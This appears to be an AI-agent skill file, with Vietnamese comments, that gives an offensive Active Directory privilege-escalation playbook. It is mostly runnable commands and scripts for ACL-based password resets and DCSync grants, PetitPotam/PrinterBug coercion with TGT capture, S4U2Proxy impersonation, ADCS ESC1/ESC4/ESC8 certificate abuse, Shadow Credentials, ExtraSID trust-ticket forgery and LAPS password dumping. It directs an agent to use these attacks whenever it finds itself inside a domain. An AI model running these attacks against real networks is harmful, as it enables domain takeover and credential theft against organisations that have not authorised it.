---
name: ad-advanced
description: "Invoke this skill when inside an Active Directory domain and need advanced privilege escalation beyond basic DA. Covers Kerberos delegation abuse (unconstrained/constrained/RBCD), ACL abuse (WriteDACL/GenericAll/GenericWrite), cross-domain/forest trust attacks, ADCS ESC1-8 chains, and Shadow Credentials."
---

# ad-advanced: advanced Active Directory privilege escalation

## Decision tree

```
Have domain user (any)      → Section A (ACL abuse — check your rights)
See unconstrained delegation → Section B (printer bug / coerce)
See constrained delegation   → Section C (S4U2Proxy abuse)
See ADCS (certificate server) → Section D (ESC1-8 chain)
Have DA in one domain        → Section E (cross-domain/forest trust)
See LAPS deployed            → Section F (LAPS credential read)
```

---

## A. ACL abuse — escalate qua quyền AD object

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"
USER="lowpriv_user"
PASS="Password123!"

# Bước 1: Tìm ACL bất thường với BloodHound
# (chạy bloodhound-ce skill trước để collect data)
# Trong BloodHound UI: Cypher query:
# MATCH p=(u:User)-[:GenericAll|GenericWrite|WriteDACL|WriteOwner|ForceChangePassword]->(t) 
# WHERE u.name =~ "(?i)CURRENT_USER.*" RETURN p

# Bước 2: Khai thác theo loại ACL

# --- GenericAll/GenericWrite trên User → reset password ---
python3 -m impacket.examples.changepasswd \
  "$DOMAIN/$USER:$PASS@$DC_IP" \
  -target-user "TARGET_USER" \
  -newpass "Hacked2024!" \
  -newhash "" 2>/dev/null || \
python3 - << 'EOF'
from impacket.dcerpc.v5 import samr, transport
# Reset password via SAMR
print("[*] Use bloodyAD for GenericAll password reset:")
print("    python3 -m bloodyad -u USER -p PASS -d DOMAIN --host DC_IP changePassword TARGET_USER 'NewPass123!'")
EOF

# --- GenericWrite trên Computer → Shadow Credentials (Section D) ---
# --- WriteDACL trên Domain → grant DCSync rights ---
python3 - << 'EOF'
print("[*] WriteDACL on Domain object → add DCSync rights to our user:")
print("    Use impacket dacledit:")
print("    python3 -m impacket.examples.dacledit -action 'write' \\")
print("      -rights 'DCSync' -principal USER \\")
print("      -target-dn 'DC=CORP,DC=LOCAL' \\")
print("      'DOMAIN/USER:PASS@DC_IP'")
EOF

# --- ForceChangePassword → đổi pass không cần biết pass cũ ---
python3 -m impacket.examples.changepasswd \
  "$DOMAIN/$USER:$PASS@$DC_IP" \
  -target-user "TARGET_USER" \
  -newpass "Hacked2024!" 2>/dev/null

# --- WriteOwner → take ownership rồi WriteDACL ---
echo "[*] WriteOwner: use PowerView (via MSF session):"
echo "  Set-DomainObjectOwner -Identity TARGET -OwnerIdentity OURUSER"
echo "  Add-DomainObjectAcl -TargetIdentity TARGET -PrincipalIdentity OURUSER -Rights All"
```

---

## B. Unconstrained Delegation → coerce DA

**Unconstrained delegation**: máy được phép giả mạo BẤT KỲ user nào khi user đó kết nối đến máy này. Nếu có DC kết nối → lấy được TGT của DC account → DCSync.

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"

# Bước 1: Tìm máy có unconstrained delegation
python3 - << 'EOF'
from impacket.ldap import ldap, ldapasn1
from impacket.ldap import ldaptypes
import sys

domain = "CORP.LOCAL"
user = "user"
password = "pass"
dc_ip = "DC_IP"

try:
    l = ldap.LDAPConnection(f"ldap://{dc_ip}")
    l.login(user, password, domain)
    
    # UAC 0x80000 = TRUSTED_FOR_DELEGATION (unconstrained)
    l.search(
        searchBase=f"DC={',DC='.join(domain.split('.'))}",
        searchFilter="(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))",
        attributes=["name", "dNSHostName"]
    )
    for entry in l._entries:
        name = str(entry["attributes"]["name"])
        dns = str(entry["attributes"].get("dNSHostName","?"))
        print(f"[UNCONSTRAINED] {name} ({dns})")
except Exception as e:
    print(f"[-] {e}")
    print("[*] Alternative: run bloodhound — query Computers with Unconstrained Delegation")
EOF

# Bước 2: Coerce DC để connect vào máy có unconstrained delegation
# Từ máy có unconstrained delegation, monitor TGT cache
# Coerce DC bằng PrinterBug (MS-RPRN) hoặc PetitPotam (MS-EFSRPC)

# PetitPotam coerce
python3 - << 'EOF'
print("[*] PetitPotam coerce — force DC to authenticate to our unconstrained machine:")
print("    python3 PetitPotam.py -u USER -p PASS -d DOMAIN UNCONSTRAINED_MACHINE_IP DC_IP")
print()
print("[*] OR PrinterBug:")
print("    python3 printerbug.py DOMAIN/USER:PASS@DC_IP UNCONSTRAINED_MACHINE_IP")
print()
print("[*] On unconstrained machine, capture TGT with Rubeus:")
print("    Rubeus.exe monitor /interval:5 /filteruser:DC01$")
print("    → When DC connects: TGT for DC$ account appears")
print()
print("[*] Use TGT to DCSync:")
print("    export KRB5CCNAME=dc01.ccache")
print("    python3 -m impacket.examples.secretsdump -k -no-pass DOMAIN/DC01$@DC_IP")
EOF
```

---

## C. Constrained Delegation → S4U2Proxy

**Constrained delegation**: máy/service được phép impersonate user đến **một số service cụ thể**. Ta giả mạo Domain Admin đến service đó.

```bash
# Bước 1: Tìm accounts có constrained delegation
python3 - << 'EOF'
print("[*] Find constrained delegation accounts via BloodHound:")
print("    MATCH (c) WHERE c.allowedtodelegate IS NOT NULL RETURN c.name, c.allowedtodelegate")
print()
print("[*] OR impacket findDelegation:")
print("    python3 -m impacket.examples.findDelegation DOMAIN/USER:PASS@DC_IP")
EOF

# Bước 2: Nếu có hash/ticket của service account → S4U2Self + S4U2Proxy
SERVICE_USER="svcWebApp"
SERVICE_HASH="NTLM_HASH"
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"
TARGET_SPN="cifs/fileserver.corp.local"
IMPERSONATE="administrator"

# Request service ticket impersonating DA
python3 -m impacket.examples.getST \
  -spn $TARGET_SPN \
  -impersonate $IMPERSONATE \
  -hashes ":$SERVICE_HASH" \
  "$DOMAIN/$SERVICE_USER" \
  -dc-ip $DC_IP

export KRB5CCNAME=administrator@${TARGET_SPN/\//_}.ccache

# Access the service as DA
python3 -m impacket.examples.smbclient \
  -k -no-pass \
  "$DOMAIN/$IMPERSONATE@fileserver.corp.local"
```

---

## D. ADCS ESC1-8 — certificate-based privilege escalation

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP.LOCAL"
USER="lowpriv_user"
PASS="Password123!"
CA="CORP-CA"

# Bước 1: Scan với certipy
certipy find \
  -u "$USER@$DOMAIN" \
  -p "$PASS" \
  -dc-ip $DC_IP \
  -stdout 2>/dev/null | grep -A5 "ESC"

# ESC1: Template cho phép SAN (Subject Alternative Name) tùy ý
# → Request cert với SAN = administrator@domain → login as DA

# ESC1 exploit
certipy req \
  -u "$USER@$DOMAIN" \
  -p "$PASS" \
  -ca $CA \
  -template "VULNERABLE_TEMPLATE" \
  -upn "administrator@$DOMAIN" \
  -dc-ip $DC_IP

# Auth với cert → get TGT
certipy auth \
  -pfx administrator.pfx \
  -dc-ip $DC_IP

# → Tạo file administrator.ccache → dùng như Pass-the-Ticket
export KRB5CCNAME=administrator.ccache
python3 -m impacket.examples.secretsdump -k -no-pass "$DOMAIN/administrator@$DC_IP"

# ESC4: Write rights on template → modify template to allow SAN
certipy template \
  -u "$USER@$DOMAIN" \
  -p "$PASS" \
  -template "WRITABLE_TEMPLATE" \
  -save-old \
  -dc-ip $DC_IP

# ESC8: Web enrollment NTLM relay → get cert as DC
# 1. Coerce DC to authenticate (PetitPotam)
# 2. Relay NTLM to AD CS web enrollment
python3 -m impacket.examples.ntlmrelayx \
  -t "http://$CA/certsrv/certfnsh.asp" \
  --adcs \
  --template "DomainController" \
  -smb2support
```

### Shadow Credentials (GenericWrite on Computer)

```bash
# Nếu có GenericWrite trên computer account → thêm shadow credential
# → Authenticate as that computer account

certipy shadow auto \
  -u "$USER@$DOMAIN" \
  -p "$PASS" \
  -account "TARGET_COMPUTER$" \
  -dc-ip $DC_IP

# Trả về NT hash của computer account → dùng secretsdump
```

---

## E. Cross-domain / Forest Trust attack

```bash
DOMAIN_A="CORP.LOCAL"       # domain ta đang control (DA)
DOMAIN_B="PARTNER.LOCAL"    # domain target qua trust
DC_A="10.0.0.1"
DC_B="10.1.0.1"

# Bước 1: Enumerate trusts
python3 -m impacket.examples.lsadump \
  "$DOMAIN_A/administrator:$PASS@$DC_A" \
  --no-pass 2>/dev/null | grep -A3 "trust"

# Bước 2: Lấy trust key (cần DA trên DOMAIN_A)
python3 -m impacket.examples.secretsdump \
  "$DOMAIN_A/administrator:$PASS@$DC_A" \
  -just-dc-user "$DOMAIN_B\$" 2>/dev/null

# Bước 3: Forge inter-realm TGT (ExtraSID attack)
# Thêm SID của Enterprise Admins của DOMAIN_B vào ticket
KRBTGT_HASH_A="HASH"
DOMAIN_A_SID="S-1-5-21-AAAA"
DOMAIN_B_EA_SID="S-1-5-21-BBBB-519"  # Enterprise Admins SID
TRUST_KEY="TRUST_KEY_HASH"

python3 -m impacket.examples.ticketer \
  -nthash $TRUST_KEY \
  -domain-sid $DOMAIN_A_SID \
  -domain $DOMAIN_A \
  -extra-sid $DOMAIN_B_EA_SID \
  -spn "krbtgt/$DOMAIN_B" \
  administrator

export KRB5CCNAME=administrator.ccache
python3 -m impacket.examples.psexec \
  -k -no-pass \
  "$DOMAIN_A/administrator@$DC_B"
```

---

## F. LAPS — đọc local admin password

```bash
# LAPS lưu local admin password trong AD attribute ms-Mcs-AdmPwd
# Chỉ đọc được nếu user có quyền ReadProperty trên attribute đó

python3 - << 'EOF'
from impacket.ldap import ldap

domain = "CORP.LOCAL"
user = "user"
password = "pass"
dc_ip = "DC_IP"

l = ldap.LDAPConnection(f"ldap://{dc_ip}")
l.login(user, password, domain)
l.search(
    searchBase=f"DC={',DC='.join(domain.split('.'))}",
    searchFilter="(&(objectCategory=computer)(ms-Mcs-AdmPwd=*))",
    attributes=["name", "ms-Mcs-AdmPwd", "ms-Mcs-AdmPwdExpirationTime"]
)
for entry in l._entries:
    name = str(entry["attributes"]["name"])
    pwd  = str(entry["attributes"].get("ms-Mcs-AdmPwd","(no access)"))
    print(f"[LAPS] {name}: {pwd}")
EOF

# Nếu có certipy / crackmapexec:
# crackmapexec ldap DC_IP -u USER -p PASS -M laps
```
